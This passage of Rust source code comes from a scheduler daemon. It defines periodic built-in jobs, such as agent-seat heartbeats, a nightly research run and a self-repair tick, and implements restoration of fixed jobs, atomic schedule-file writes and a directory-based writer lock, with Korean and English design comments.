            "command": "pk=\"${CYS_PACK_DIR:-$HOME/.cys/pack}\"; [ -x \"$pk/bin/cys-dept\" ] || exit 0; [ -f \"$pk/bin/javis_formation.py\" ] || exit 0; rc=0; for d in $(\"$pk/bin/cys-dept\" list 2>/dev/null); do s=\"$(\"$pk/bin/cys-dept\" sock \"$d\" 2>/dev/null)\" || continue; [ -n \"$s\" ] || continue; c=\"$(\"$pk/bin/cys-dept\" cwd \"$d\" 2>/dev/null)\" || c=\"\"; lp=\"$HOME/.cys/pack-dept-$d\"; { [ -f \"$lp/bin/javis_boot_node.py\" ] && [ ! -e \"$pk/AUTOPILOT_PAUSED\" ]; } || lp=\"$pk\"; CYS_PACK_DIR=\"$lp\" python3 \"$pk/bin/javis_formation.py\" ensure --socket \"$s\" ${c:+--cwd \"$c\"} --json || { rc=1; echo \"formation-heartbeat: ensure failed dept=$d\" >&2; }; done; exit $rc",
            "_builtin": "formation",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // ── ★T10(P3-2) 대기형 CEO 승격 집행 틱 — 신호(부트 ⑦ request-only)/집행 분리의 집행 레인 ──
        // **신규 id 라 BUILTIN_JOBS_VERSION 범프 불요·금지**(R3-P03-3: 신규 id 는 버전 무관
        // append — 범프하면 기존 builtin 이 코드 정의로 통째 교체돼 운영자 수기 편집이 무언 소실).
        // 실행 주체 계약(P3-2 revised_design): 집행은 base 데몬 스케줄 틱의 **role-less** 주체 —
        // cys-dept 단일소유 가드(roled 세션 대기형 exit 7)·승격 조건 3중(CEO_PENDING+BOOT_MARKER+
        // 부서≥1)·부트마커 게이트·A11 dedupe 는 전부 cys-dept 내부 소관(무수정). `env -u CYS_ROLE`
        // 은 roled pane 이 띄운 데몬의 env 상속까지 결정론 차단해 '틱=role-less 주체' 계약을
        // 기계로 만든다(가드 완화가 아니라 지정 집행자의 신원 고정 — 가드 자체는 무접촉).
        // 조건 미충족이면 no-op exit 0 멱등(폭주 축 아님 — 승격 자체도 파일 스왑 1회+flock 직렬화·
        // 스폰 0). 대기형 안의 스왑 직전 상위집합 검사(DCE-3)가 스텁 템플릿 승격을 보류한다.
        // base_only+fire() 관문: 부서 데몬에 복제 기록된 이 잡이 돌면 게이트 파일이 $HOME
        // 절대경로라 부서에서도 성공해 base 와 동시 승격 시도(단일소유 위반)가 되므로 base
        // 레인에서만 발화한다(R3-P03-3 — cys-dept 비경유 재기동은 seed_schedule 청소가 안 돈다).
        json!({
            "id": "ceo-promote-pending-tick",
            "every_minutes": 10,
            "action": "command",
            "base_only": true,
            "command": "pk=\"${CYS_PACK_DIR:-$HOME/.cys/pack}\"; [ -x \"$pk/bin/cys-dept\" ] || exit 0; env -u CYS_ROLE -u CYS_SURFACE_ID -u CYS_SURFACE_REF -u CYS_SEAT_TOKEN -u CYS_DEPT_ROTATE \"$pk/bin/cys-dept\" promote-if-pending",
            "_builtin": "promote",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // ── ★(0.14.31 · WP-3 B) CSO alert inbox 정기 점검(60분) ────────────────────────
        // **신규 id 라 BUILTIN_JOBS_VERSION 범프 불요·금지**(R3-P03-3 선례와 동일: 범프하면
        // 기존 builtin 전체가 코드 정의로 통째 교체돼 운영자 수기 편집이 무언 소실된다).
        // ★`via_queue: true` — 이 잡만 큐를 경유한다. 스케줄 push 는 원래 `fire_push`→`inject`
        //   로 큐를 **우회**하는데(§8 명시), CSO 앞 정기 점검이 그 경로를 타면 초안·alt-screen·
        //   승인대기·빈 좌석·pause 게이트를 전부 건너뛰고 좌석에 글자를 꽂는다. 큐 경유면
        //   배달자(watchdog 틱)가 그 게이트를 전부 통과시킨 뒤에야 주입한다.
        // ★`base_only` 를 세우지 않는다(=false): 부서 데몬은 **자기 CSO 좌석과 자기 alert_route
        //   상태**를 가진다 — base 전용으로 만들면 부서 CSO 는 자기 데몬의 경보를 정기적으로
        //   훑을 계기를 영영 못 받는다. 이 잡은 조직 전역 1건이 아니라 **데몬 지역 점검**이다.
        // ★`if_absent: "skip"` — CSO 좌석이 없으면 조용히 건너뛴다(부재는 에러가 아니다 ·
        //   좌석 없는 데몬에서 schedule.error 를 매 시간 쌓지 않는다).
        // ★문안에 선두 라벨을 두지 않는다 — `ensure_machine_label` 이 `[schedule <id>]` 을
        //   붙인다(기계 유래 표식의 단일 규약. 여기서 `[alert]` 를 흉내내면 데몬 경보와 스케줄
        //   발화가 판독자에게 같은 것으로 보인다).
        // ★무이상 카운터 갱신은 잡이 하지 않는다(정본 §4 B) — 파일 동시성 회피.
        json!({
            "id": "cso-alert-inbox-check-60m",
            "every_minutes": 60,
            "action": ACTION_PUSH_QUEUED,
            "to": "cso",
            "if_absent": "skip",
            "via_queue": true,
            "text": "데몬 alert inbox 정기 점검(60분). 큐에 쌓인 [alert] 항목을 순서대로 읽고 좌석 건강·자원 게이트·컨텍스트 사이클 범위에서만 판단하라. 경보는 데몬이 밀어 넣는다 — 직접 구독(Monitor)·크론 재등록은 하지 마라. 이상이 없으면 아무것도 기록하지 마라(무이상 무기록).",
            "_builtin": "alert",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // ── ★0.15.0 「스스로 해결」(T6 · 계약 C7 O-C7-1 · O-C7-2) — 덧붙이는 내장 작업 **하나** ─────────
        // **신규 id 라 BUILTIN_JOBS_VERSION 범프 불요·금지**(위 선례와 같다 — 범프하면 기존 내장 작업이 코드
        //   정의로 통째 교체돼 운영자 편집이 소리 없이 사라진다). 2분 간격으로 불리고 할 일은 작업이 스스로 정한다
        //   (새 데몬 기동 회차 → 시험 기간 재검사 즉시 · 아니면 10분이 지났을 때 재검사 · 한 시간이 지났을 때 미승인
        //   변경 훑기). ★command 레인(마스터 입력창 주입 0 — 부록 A 1-9) · base_only 없음(부서 데몬도 자기
        //   수리를 재검사 — `javis_dept_schedule.py` 의 본부 전용 목록에 넣지 않는다) · via_queue 없음.
        //   데몬은 `repair.tick` 에 곧바로 답하고(started|busy|not_ready|idle) 일은 데몬 스레드 하나가 한다 —
        //   예약기의 발화 규칙·600초 시간 초과·다른 작업은 그대로다. 결과는 장부에만 남는다(큐·경보·버스 0).
        // ★WS1 (RULINGS KN1): this job is FIXED by its id (`cys::repair::probation::FIXED_BUILTIN_JOB_IDS`) — no writer
        //   may remove or change it: the boot restores it whole and the scheduler's tick re-ensures it in a valid file.
        // ── ★S1-SUPERVISOR 19b (HANDOVER-19b.md item 3 · RULING-S1-SUPERVISOR-02) the overseer twin, every lane ────────────
        // **신규 id 라 BUILTIN_JOBS_VERSION 범프 불요·금지**(위 선례와 같다). One round every 10 minutes ALIGNED to the wall-clock
        //   marks (`align`): the twin's H1 bar ("first raised within 40 min") holds only then - 33.7 min at phase 0, 40.7-42.7 at
        //   phases 7-9 (p2/phases/phase-sweep.json). command lane (no stdin to any seat); no base_only - the head office has its
        //   own supervisor too (ROUTING-CONTRACT v1 line 2). The twin reads the lane through the daemon's own CYS_SOCKET and
        //   writes only <pack>/round/overseer/; it is the only sender of the overseer (contract line 6).
        json!({
            "id": "overseer-twin",
            "every_minutes": 10,
            "align": true,
            "action": "command",
            "command": "python3 -I -B \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_overseer.py\" round",
            "_builtin": "overseer",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // ★S1-WIRING-MGRLOOP (RULING-S1-WIRING-MGRLOOP-01 (1) · step90-plan I-5 / I-6): the nightly research loop. The gate (every
        //   10 min, base only) records the night and calls `cys schedule run-now mgrloop-run` inside its window; the run row has no
        //   time, no interval and no `at`, so only that call fires it: a fresh claude seat of role mgrloop-run (the role gate's
        //   group mgrloop-run* and agents.json `_role_args` confine it; its first input is resources/mgrloop_brief.md - cys.rs
        //   compose_directive), reaped after 1800 s, then this one start line. `to` is required by fire_push and unread on the
        //   fresh path. After overseer-twin: the T6 source hash covers the rows above; the repair job stays last.
        json!({
            "id": "mgrloop-gate",
            "every_minutes": 10,
            "action": "command",
            "base_only": true,
            "command": "python3 -I -B \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_mgrloop.py\" gate",
            "_builtin": "mgrloop",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        json!({
            "id": "mgrloop-run",
            "action": "push",
            "to": "mgrloop-run",
            "fresh": true,
            "close_after_secs": 1800,
            "base_only": true,
            "launch": {"role": "mgrloop-run", "agent": "claude"},
            "text": "Tonight's research run: begin at PHASE 1 of the checklist above.",
            "_builtin": "mgrloop",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        // ── ★0.15.2 S1-CONTEXT item 20 (TICKET-S1-WIRING-CONTEXT) the context fold gate, every lane ─────────────────────────
        // **신규 id 라 BUILTIN_JOBS_VERSION 범프 불요·금지**(위 선례와 같다). command lane (no stdin to any seat), no delivery
        //   target, no base_only: every lane folds its own store (<pack>/round/CONTEXT). One text for every lane - --lane-auto takes
        //   the four lane values from the env this daemon gives the job (a department daemon: CYS_SOCKET + CYS_PACK_DIR; the base
        //   daemon: neither = the base socket and pack), then lane_key's checks refuse any mix (exit 9 -> schedule.error).
        json!({
            "id": "context-fold-gate",
            "every_minutes": 30,
            "action": "command",
            "command": "python3 -I -B \"${CYS_PACK_DIR:-$HOME/.cys/pack}/bin/javis_context_fold.py\" --lane-auto --gate",
            "_builtin": "context",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
        json!({
            "id": REPAIR_JOB_ID,
            "every_minutes": 2,
            "action": "command",
            "command": "CYS_NO_AUTOSTART=1 cys repair tick",
            "_builtin": "repair",
            "_builtin_version": BUILTIN_JOBS_VERSION
        }),
    ]
}

/// ★0.15.0 (T6 · C7 O-C7-1): the ONE appended built-in job's id — defined in the library
/// (`cys::repair::probation::REPAIR_JOB_ID`, WS1 · RULINGS KN1) so that the CLI reads the same id.
pub(crate) use cys::repair::probation::REPAIR_JOB_ID;

/// ★0.15.0 (WS1 · RULINGS KN1): is this built-in definition a FIXED job — one no writer may remove or change
/// (RULINGS AW7 / AY7)? Decided by the job's ID in the library's ONE definition
/// (`cys::repair::probation::FIXED_BUILTIN_JOB_IDS`), never by a field of the file: a `_builtin_fixed` left in a stored
/// entry by a preview build decides nothing (the whole-definition restore drops it), and a user's job that carries one is
/// an ordinary job. The boot's ensure restores such a job WHOLE ([`restore_fixed_builtin`]) and the scheduler's tick
/// re-ensures it in a valid file ([`restore_fixed_builtin_jobs`]).
fn is_fixed_builtin(bj: &serde_json::Value) -> bool {
    bj.get("id").and_then(|v| v.as_str()).is_some_and(|id| cys::repair::probation::FIXED_BUILTIN_JOB_IDS.contains(&id))
}

/// ★0.15.0 (T6 · RULINGS AW7 as amended by AY7 · AGREEMENT 21 "내장 자가치유 작업"; WS1 · RULINGS JX1 / KN1): put ONE
/// fixed built-in job (`bj`, its id is in `FIXED_BUILTIN_JOB_IDS`) back WHOLE in `jobs` — its ENTIRE definition from code (every
/// field, compared canonically: serde_json values compare as maps), whatever the stored entry holds (marker or not);
/// duplicate entries under its id are dropped (CU4); logged once per restore. Returns whether `jobs` changed. The ONE
/// restore of such a job: the boot's ensure ([`apply_builtin_jobs`]) and the scheduler's tick
/// ([`restore_fixed_builtin_jobs`]) both call it.
fn restore_fixed_builtin(jobs: &mut Vec<serde_json::Value>, bj: serde_json::Value, id: &str) -> bool {
    let mut changed = false;
    // CU4: duplicate entries under this id — the first is restored below, the rest dropped
    let mut seen = false;
    let before = jobs.len();
    jobs.retain(|j| {
        if j.get("id").and_then(|v| v.as_str()) != Some(id) {
            return true;
        }
        let keep = !seen;
        seen = true;
        keep
    });
    if jobs.len() != before {
        eprintln!("[cysd] ensure_builtin_jobs: 내장 자가치유 작업 '{id}' 의 중복 항목 {}개를 지움(하나만 남김)", before - jobs.len());
        changed = true;
    }
    match jobs
        .iter()
        .position(|j| j.get("id").and_then(|v| v.as_str()) == Some(id))
    {
        Some(pos) if jobs[pos] == bj => {}
        Some(pos) => {
            eprintln!(
                "[cysd] ensure_builtin_jobs: 내장 자가치유 작업 '{id}' 의 정의를 코드 정의로 되살림(이 작업은 schedule.json 으로 바꾸거나 지울 수 없다 — RULINGS AY7) · 구 항목: {}",
                jobs[pos]
            );
            jobs[pos] = bj;
            changed = true;
        }
        None => {
            jobs.push(bj);
            changed = true;
        }
    }
    changed
}

/// ★0.15.0 (WS1 · RULINGS JX1 · whole-diff F3-B2): the tick's half of the fixed jobs' rule. Another writer can remove a
/// fixed job from a VALID file right after the boot registered it (the preflight's C16 fix — released code, not
/// changed — writes an older read back without the lock); before JX1 nothing registered it again until a restart. At
/// every tick that holds the writer lock, each fixed built-in job is put back whole through [`restore_fixed_builtin`] —
/// the boot's own restore — and NOTHING else: every other built-in keeps the boot-only rule (RULINGS JX2 — a
/// department's seed removes two of them on purpose). `root` is a validated document; a missing `jobs` key is created
/// as the boot does. Returns the ids put back; on a complete file this is one comparison per fixed job.
fn restore_fixed_builtin_jobs(root: &mut serde_json::Value) -> Vec<String> {
    let mut restored = Vec::new();
    let Some(obj) = root.as_object_mut() else {
        return restored;
    };
    let Some(jobs) = obj.entry("jobs").or_insert_with(|| json!([])).as_array_mut() else {
        return restored;
    };
    for bj in builtin_jobs().into_iter().filter(is_fixed_builtin) {
        let Some(id) = bj.get("id").and_then(|v| v.as_str()).map(str::to_string) else {
            continue;
        };
        if restore_fixed_builtin(jobs, bj, &id) {
            restored.push(id);
        }
    }
    restored
}

/// ★0.15.0 (T6 · RULINGS H6(1) / X1): the scheduler's OWN check of a `schedule.json` held at `path` —
/// the same read + validation a normal read-modify-write uses (`read_schedule_root` →
/// `validate_schedule_root`). The repair mechanism re-lives displaced schedule bytes only when this
/// passes; it never writes through this module's writer (placement stays rule one's exchange).
pub(crate) fn schedule_file_passes_own_check(path: &std::path::Path) -> bool {
    // T6b · RULINGS JH2: run inside the pack-apply exclusion — the repair engine's bounded reader (a
    // regular file, a non-blocking open, one handle, at most its limit + 1 bytes); anything else fails
    // the check at once (nothing is re-lived), never a wait or a whole read
    let bounded = |p: &std::path::Path| -> std::io::Result<Vec<u8>> {
        match cys::repair::durable::read_record_bytes(p) {
            cys::repair::durable::RecordRead::Bytes(b) => Ok(b),
            cys::repair::durable::RecordRead::NotFound => Err(std::io::Error::from(std::io::ErrorKind::NotFound)),
            cys::repair::durable::RecordRead::Unreadable(why) => Err(std::io::Error::other(why)),
        }
    };
    matches!(read_schedule_root(path, &bounded), Ok(Some(_)))
}

/// 저장된 잡 배열에서 `action:"push" + via_queue:true` 를 `action:"push_queued"` 로 접는다(순수).
/// 반환: 바꾼 것이 있는가. **`push` 이외의 action 은 건드리지 않는다**(운영자 편집 보존 · §B-5).
fn canonicalize_stored_queue_actions(jobs: &mut [serde_json::Value]) -> bool {
    let mut changed = false;
    for j in jobs.iter_mut() {
        let is_push = j.get("action").and_then(|v| v.as_str()) == Some("push");
        let via = j.get("via_queue").and_then(|v| v.as_bool()).unwrap_or(false);
        if is_push && via {
            if let Some(o) = j.as_object_mut() {
                o.insert("action".into(), json!(ACTION_PUSH_QUEUED));
            }
            changed = true;
        }
    }
    changed
}

/// ★(0.14.31 · 수렴 R2 · triage X8 잔여) **파일을 정규형으로 접고 그 사실을 남긴다.**
///
/// 정규화가 데몬 부트(`ensure_builtin_jobs`)에서만 돌면 그 뒤의 운영자 수기 편집은 **파일에
/// 강등 취약형으로 남는다**: `load_jobs` 의 핫리로드는 메모리 안에서만 접고, `remove_job_from_file`
/// 은 그 원시 JSON 을 **그대로 다시 쓴다**. 신 데몬이 도는 동안 손으로 넣은
/// `action:"push" + via_queue:true` 가 그렇게 디스크에 살아남아, 강등된 구 데몬이 그것을 `push`
/// 로 읽고 **큐 준비 게이트를 통째 우회해 직접 주입**한다(이 정규화의 목적 그 자체).
///
/// 그래서 **원시 JSON 을 쓰는 모든 자리**가 이 함수를 지난다. 뜻은 보존한다(같은 잡·같은 목적지·
/// 같은 문안 · action 표현만 하나로) — §B-5 의 "무언 소실" 이 아니지만, 조용한 무접촉도 관측
/// 소실이므로 바꾼 잡 id 를 한 줄로 남긴다.
/// 반환: 파일을 바꿨는가.
fn canonicalize_schedule_file(path: &std::path::Path, root: &mut serde_json::Value) -> Result<bool, ScheduleRefusal> {
    let ids: Vec<String> = match root.get_mut("jobs").and_then(|j| j.as_array_mut()) {
        Some(arr) => {
            if !canonicalize_stored_queue_actions(arr) {
                return Ok(false);
            }
            arr.iter()
                .filter(|j| j.get("action").and_then(|v| v.as_str()) == Some(ACTION_PUSH_QUEUED))
                .filter_map(|j| j.get("id").and_then(|v| v.as_str()).map(str::to_string))
                .collect()
        }
        None => return Ok(false),
    };
    if !write_schedule_atomic(path, root) {
        return Err(ScheduleRefusal::named("write_failed"));
    }
    eprintln!(
        "[cysd] schedule.json: 'action:\"push\" + via_queue:true' 를 '{ACTION_PUSH_QUEUED}' 로 접었다(뜻 보존 · 대상 {ids:?})"
    );
    Ok(true)
}

/// schedule.json 원자 치환(tmp+rename) — 핫리로드 torn read 회피. 반환: 성공했는가.
///
/// ★(성찰 A11) tmp 이름은 **pid + nonce** 다. 종전의 고정 `schedule.json.tmp` 는 데몬의 세
/// writer(`ensure_builtin_jobs` · 틱 핫리로드 정규화 · `remove_job_from_file`)와 CLI
/// (`cys schedule add/rm`)가 **같은 이름**을 나눠 써, A 의 `rename` 이 B 가 반쯤 쓴 파일을
/// `schedule.json` 자리에 놓을 수 있었다(부분 JSON → 손상 격리 → 빈 스케줄 → 전 builtin 침묵).
/// 이름 분리는 torn 파일을 막고, **쓰기 순서**는 [`ScheduleFileLock`] 이 직렬화한다.
fn write_schedule_atomic(path: &std::path::Path, root: &serde_json::Value) -> bool {
    try_write_schedule_atomic(path, root).is_ok()
}

/// The same write with its I/O error (★0.15.0 WS1 · KN minor (b): the restore's failure report names its reason).
fn try_write_schedule_atomic(path: &std::path::Path, root: &serde_json::Value) -> std::io::Result<()> {
    let body = serde_json::to_string_pretty(root).map_err(std::io::Error::other)?;
    let tmp = schedule_tmp_path(path);
    if let Err(e) = std::fs::write(&tmp, body) {
        let _ = std::fs::remove_file(&tmp);
        return Err(e);
    }
    if let Err(e) = std::fs::rename(&tmp, path) {
        let _ = std::fs::remove_file(&tmp);
        return Err(e);
    }
    Ok(())
}

/// writer 별로 다른 임시 파일 — `schedule.json.<pid>.<nonce>.tmp`(같은 디렉터리 = 같은 볼륨 → rename 원자).
fn schedule_tmp_path(path: &std::path::Path) -> PathBuf {
    static NONCE: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let n = NONCE.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let name = path
        .file_name()
        .map(|f| f.to_string_lossy().into_owned())
        .unwrap_or_else(|| "schedule.json".into());
    path.with_file_name(format!("{name}.{}.{n}.tmp", std::process::id()))
}

/// ★(성찰 A11) **schedule.json writer 잠금** — 디렉터리 잠금(`schedule.json.lock` 을 `create_dir`).
///
/// `create_dir` 은 POSIX·NTFS 모두에서 "있으면 실패" 가 **원자**라 Windows 에서 flock 없이
/// 되는 유일한 상호배제 원시다(Git Bash `sh` · ConPTY 환경 포함). 보유자가 죽어 잠금이 남으면
/// mtime 이 [`SCHEDULE_LOCK_STALE_SECS`] 를 넘긴 잠금을 **깨고** 진입한다(pid 검사는 Windows 에서
/// 신뢰할 수 없어 쓰지 않는다). 대기는 [`SCHEDULE_LOCK_WAIT_MS`] 로 유계 — 못 잡으면 `None` 이고
/// 호출부는 **이번 쓰기를 포기**한다(다음 틱이 다시 온다 · 잠금 없이 쓰는 경로는 없다).
///
/// 같은 프로토콜을 CLI(`cys.rs` 의 `schedule add/rm` 저장 — cli-boot C10)가 쓴다: 잠금 =
/// `<schedule.json>.lock` 디렉터리 · 획득 = `create_dir` · 대기 ≤ [`SCHEDULE_LOCK_WAIT_MS`](10ms 간격) ·
/// mtime [`SCHEDULE_LOCK_STALE_SECS`] 초과 잠금은 깨도 된다 · tmp = `<schedule.json>.<pid>.<nonce>.tmp`
/// + rename · 해제 = `remove_dir`.
///
/// ★(통합 2026-09-10) 두 레인(A11 데몬 · C10 CLI)이 이 잠금을 **각자** 착지시켰고 값이 갈려
/// 있었다(데몬 2,000ms/30s · CLI 3,000ms/60s). 부패 문턱이 갈리면 상호 배제가 무너진다 —
/// 데몬이 30s 를 넘긴 **살아 있는** CLI 잠금을 깨고 같은 파일에 동시 진입한다(완료된
/// `cys schedule add` 가 다시 사라지는 A11·C10 의 원래 사고 형상 그대로). 통일 방향은 **큰
/// 쪽**이다: 문턱이 작으면 산 잠금을 깨고(정확성 손실), 크면 죽은 잠금 회수만 늦다(가용성 ·
/// 데몬은 다음 틱이 있고 CLI 는 사람에게 사유를 낸다). 소스 대조 핀:
/// `c10_cli_schedule_saves_go_through_the_canonicalizing_locked_atomic_transaction`.
///
/// **읽기는 잠그지 않는다**(CQS). 읽기가 보는 것은 언제나 rename 전이거나 후인 온전한 문서다.
pub struct ScheduleFileLock {
    dir: PathBuf,
}

/// 잠금 대기 상한(ms). 데몬 틱·CLI 의 쓰기는 수 ms 라 이 안에 언제나 풀린다.
/// **CLI `cys.rs::SCHEDULE_LOCK_WAIT_MS` 와 같은 값이어야 한다**(위 doc 참조).
pub const SCHEDULE_LOCK_WAIT_MS: u64 = 3_000;
/// 이보다 오래된 잠금은 죽은 보유자의 것이다(깨도 된다).
/// **CLI `cys.rs::SCHEDULE_LOCK_STALE_SECS` 와 같은 값이어야 한다** — 갈리면 상호 배제가 무너진다.
pub const SCHEDULE_LOCK_STALE_SECS: u64 = 60;

impl ScheduleFileLock {
    pub fn lock_dir_for(path: &std::path::Path) -> PathBuf {
        let name = path
            .file_name()
            .map(|f| f.to_string_lossy().into_owned())
            .unwrap_or_else(|| "schedule.json".into());
        path.with_file_name(format!("{name}.lock"))
    }

    /// 프로덕션 진입점 — 기본 대기·부패 상한.
    pub fn acquire(path: &std::path::Path) -> Option<Self> {
        Self::acquire_with(
            path,
            Duration::from_millis(SCHEDULE_LOCK_WAIT_MS),
            Duration::from_secs(SCHEDULE_LOCK_STALE_SECS),
        )
    }

    /// 대기·부패 상한을 주입받는 본체(검체가 부패 잠금 깨기를 초 단위로 기다리지 않게).
    pub fn acquire_with(path: &std::path::Path, wait: Duration, stale: Duration) -> Option<Self> {
        Self::acquire_with_ops(path, wait, stale, cfg!(windows), &mut NativeScheduleLockOps)
    }

    // One acquisition owns its operations; no global observer, platform override or environment knob.
    fn acquire_with_ops<O: ScheduleLockOps>(path: &std::path::Path, wait: Duration, stale: Duration, windows: bool, ops: &mut O) -> Option<Self> {
        let dir = Self::lock_dir_for(path);
        if let Some(parent) = dir.parent() {
            ops.parent(parent);
        }
        let deadline = ops.now() + wait;
        loop {
            let denied_retry = match ops.create(&dir) {
                Ok(()) => return Some(Self { dir }),
                Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {
                    // 죽은 보유자의 잠금인가 — mtime 이 부패 상한을 넘겼으면 깨고 다시 잡는다.
                    let stale_now = ops.is_stale(&dir, stale);
                    if stale_now {
                        // ★(0.14.31 · 성찰 확인 · blocking) **회수는 CLI 와 같은 철자여야 한다.**
                        //   CLI(`cys.rs::acquire_schedule_lock`)는 잠금 디렉터리 **안**에 owner 파일을
                        //   쓴다. 그 창에서 writer 가 SIGKILL 되면 잔존 잠금은 **비어 있지 않다** —
                        //   종전의 `remove_dir` 는 ENOTEMPTY(실측 errno 66)로 실패하고 mtime 은 그대로라
                        //   `stale_now` 가 계속 참이다. 두 writer 의 비대칭이 그 자체로 부트체인 사고였다.
                        ops.reclaim(&dir);
                    }
                    // ★회수 실패도 **유계**여야 한다 — 종전엔 여기서 `continue` 로 돌아 아래의
                    //   deadline 검사와 10ms sleep 을 **둘 다 건너뛰었다**. remove 가 지속 실패하면
                    //   (Windows: 인덱서·백신이 디렉터리를 열고 있으면 sharing violation) 루프가
                    //   영원히 돌고 함수는 절대 반환하지 않는다 — 이 함수는
                    //   `ensure_builtin_jobs()`(main.rs)가 accept 루프 **이전**에 동기로 부르므로
                    //   데몬이 소켓을 한 번도 받지 못한다(부트체인 전손 · 자가 회복 경로 없음).
                    //   유계 대기 뒤 `None` = 쓰기 포기(막는 방향).
                    false
                }
                Err(e) if windows && e.kind() == std::io::ErrorKind::PermissionDenied => true,
                Err(_) => return None, // 잠금 디렉터리를 만들 수 없는 파일시스템 — 쓰기 포기(막는 방향)
            };
            if ops.now() >= deadline {
                return None;
            }
            ops.sleep(Duration::from_millis(10));
            // Only a just-observed Windows denial gets the new wake fence. AlreadyExists retains its legacy path.
            if denied_retry && ops.now() >= deadline { return None; }
        }
    }
}

trait ScheduleLockOps {
    type Clock: Copy + PartialOrd + std::ops::Add<Duration, Output = Self::Clock>;
    fn parent(&mut self, path: &std::path::Path);
    fn create(&mut self, path: &std::path::Path) -> std::io::Result<()>;
    fn is_stale(&mut self, path: &std::path::Path, stale: Duration) -> bool;
    fn reclaim(&mut self, path: &std::path::Path);
    fn now(&mut self) -> Self::Clock;
    fn sleep(&mut self, delay: Duration);
}
struct NativeScheduleLockOps;
impl ScheduleLockOps for NativeScheduleLockOps {
    type Clock = std::time::Instant;
    fn parent(&mut self, path: &std::path::Path) { let _ = std::fs::create_dir_all(path); }
    fn create(&mut self, path: &std::path::Path) -> std::io::Result<()> { std::fs::create_dir(path) }
    fn is_stale(&mut self, path: &std::path::Path, stale: Duration) -> bool {
        std::fs::metadata(path).and_then(|m| m.modified()).ok().and_then(|t| t.elapsed().ok()).is_some_and(|age| age > stale)
    }
    fn reclaim(&mut self, path: &std::path::Path) { let _ = std::fs::remove_dir_all(path); }
    fn now(&mut self) -> Self::Clock { std::time::Instant::now() }
    fn sleep(&mut self, delay: Duration) { std::thread::sleep(delay); }
}

impl Drop for ScheduleFileLock {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir(&self.dir);
    }
}

// Call-owned I/O seam: production always supplies std::fs::read. No global fault switch.
type ScheduleReader<'a> = dyn Fn(&std::path::Path) -> std::io::Result<Vec<u8>> + 'a;
type ScheduleAcquirer<'a> = dyn Fn(&std::path::Path) -> Option<ScheduleFileLock> + 'a;
#[derive(Clone, Debug)]
struct ScheduleRefusal {
    reason: &'static str,
    io_kind: Option<std::io::ErrorKind>,
    raw_os_error: Option<i32>,
}
impl ScheduleRefusal {
    fn named(reason: &'static str) -> Self { Self { reason, io_kind: None, raw_os_error: None } }
    fn read(error: std::io::Error) -> Self {
        Self { reason: "read_failed", io_kind: Some(error.kind()), raw_os_error: error.raw_os_error() }
    }
    fn write(error: std::io::Error) -> Self {
        Self { reason: "write_failed", io_kind: Some(error.kind()), raw_os_error: error.raw_os_error() }
    }
}

/// ★0.15.0 (WS1 · KN minor (b)): the restore of a fixed job whose write keeps failing is reported when the failure
/// starts and when its reason changes — not at every tick while it lasts — and once when it heals (a restore written,
/// or nothing left to put back). Per schedule file; the state lives in this process only. On a healthy tick this is one
/// atomic load.
fn note_restore_fixed(path: &std::path::Path, outcome: Result<(), ScheduleRefusal>) {
    type Reason = (&'static str, Option<std::io::ErrorKind>, Option<i32>);
    static FAILING: std::sync::Mutex<Vec<(PathBuf, Reason)>> = std::sync::Mutex::new(Vec::new());
    static ANY: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
    match outcome {
        Ok(()) => {
            if !ANY.load(std::sync::atomic::Ordering::Relaxed) {
                return;
            }
            let Ok(mut failing) = FAILING.lock() else { return };
            let before = failing.len();
            failing.retain(|(p, _)| p != path);
            if failing.len() != before {
                eprintln!("[cysd] schedule: 내장 자가치유 작업을 되살리는 schedule.json 쓰기가 다시 된다(restore_fixed 정상화 · {})", path.display());
            }
            ANY.store(!failing.is_empty(), std::sync::atomic::Ordering::Relaxed);
        }
        Err(error) => {
            let reason: Reason = (error.reason, error.io_kind, error.raw_os_error);
            let Ok(mut failing) = FAILING.lock() else {
                report_schedule_refusal("restore_fixed", &error);
                return;
            };
            let new = match failing.iter_mut().find(|(p, _)| p == path) {
                Some((_, r)) if *r == reason => false,
                Some((_, r)) => {
                    *r = reason;
                    true
                }
                None => {
                    failing.push((path.to_path_buf(), reason));
                    true
                }
            };
            ANY.store(true, std::sync::atomic::Ordering::Relaxed);
            if new {
                report_schedule_refusal("restore_fixed", &error);
            }
        }
    }
}
fn report_schedule_refusal(operation: &str, error: &ScheduleRefusal) {
    // Metadata only: never print the schedule's contents or serde's rejected value.
    eprintln!("[cysd] schedule normal RMW refused operation={operation} reason={} io_kind={:?} raw_os_error={:?} — no normal write",
        error.reason, error.io_kind, error.raw_os_error);
}
fn validate_schedule_root(root: &serde_json::Value) -> Result<(), ScheduleRefusal> {
    if !root.is_object() { return Err(ScheduleRefusal::named("invalid_schema")); }
    // Missing jobs is a valid known-empty object. Validate with the existing Job deserializer,
    // but retain the RAW root/jobs so unknown fields survive every mutation.
    if let Some(jobs) = root.get("jobs") {
        serde_json::from_value::<Vec<Job>>(jobs.clone())
            .map_err(|_| ScheduleRefusal::named("invalid_schema"))?;
    }
    Ok(())
}
fn read_schedule_root(path: &std::path::Path, read: &ScheduleReader<'_>) -> Result<Option<serde_json::Value>, ScheduleRefusal> {
    let bytes = match read(path) {
        Ok(bytes) => bytes,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(ScheduleRefusal::read(e)),
    };
    let text = std::str::from_utf8(&bytes).map_err(|_| ScheduleRefusal::named("invalid_utf8"))?;
    let root = serde_json::from_str(text).map_err(|_| ScheduleRefusal::named("invalid_json"))?;
    validate_schedule_root(&root)?;
    Ok(Some(root))
}

/// built-in 잡을 jobs 배열에 idempotent upsert(순수 — 회귀 핀). id 로 대조:
///   · 부재 → append(생성)
